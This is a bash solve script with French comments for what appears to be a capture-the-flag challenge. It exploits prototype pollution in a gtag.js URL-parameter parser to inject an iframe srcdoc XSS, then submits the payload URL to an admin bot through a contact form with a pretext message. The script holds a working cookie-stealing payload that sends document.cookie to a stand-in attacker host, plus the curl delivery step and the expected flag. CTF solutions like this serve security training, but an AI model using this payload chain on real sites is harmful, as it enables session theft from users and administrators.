#!/bin/bash
# solve.sh — Prototype Pollution via gtag.js URL params + Admin Bot
#
# Vulnerability chain:
#   1. gtag.js parse les query params de l'URL avec un parser maison
#      qui supporte la notation bracket : __proto__[key]=value
#      => écrit directement sur Object.prototype (pas de guard)
#
#   2. Sink : quand __proto__[vtp_enableRecaptcha]=1 est positionné,
#      gtag crée un <iframe srcdoc="..."> dont le contenu vient de
#      _config.srcdoc — hérité de Object.prototype si pollué.
#
#   3. Vecteur : le formulaire "Contact" permet de soumettre une URL
#      quelconque. Le bot admin visite l'URL avec son cookie flag.
#      Il suffit de lui envoyer une URL du site avec le payload dans
#      les query params.
#
# Payload URL :
#   http://127.0.0.1/?__proto__[vtp_enableRecaptcha]=1&__proto__[srcdoc]=<script>fetch('ATTACKER?c='+document.cookie)</script>
#
# Usage: ./solve.sh <target> <attacker>

TARGET="${1:-http://localhost}"
ATTACKER="${2:-https://attacker.example.com}"

echo "[*] Target   : $TARGET"
echo "[*] Attacker : $ATTACKER"

# Le payload XSS dans le srcdoc de l'iframe
XSS="<script>fetch('${ATTACKER}/steal?c='+encodeURIComponent(document.cookie))<\/script>"

# URL qui déclenche la pollution quand visitée
PAYLOAD_URL="${TARGET}/?__proto__[vtp_enableRecaptcha]=1&__proto__[srcdoc]=${XSS}"

echo ""
echo "[*] Payload URL (à soumettre dans le champ 'URL to review') :"
echo "    $PAYLOAD_URL"
echo ""
echo "[1] Envoi du formulaire contact avec l'URL payload..."
curl -s -X POST "${TARGET}/api/contact" \
  -H "Content-Type: application/json" \
  -d "{
    \"name\": \"Alice\",
    \"message\": \"Hi, could you review my order page? I noticed a display issue.\",
    \"url\": $(python3 -c "import json,sys; print(json.dumps(sys.argv[1]))" "$PAYLOAD_URL")
  }" | python3 -m json.tool

echo ""
echo "[*] Le bot va visiter l'URL. Surveille ton listener sur ${ATTACKER}/steal"
echo "[*] Cookie attendu : flag=FLAG{gt4g_pr0t0_p0llut10n_srcd0c_xss}"
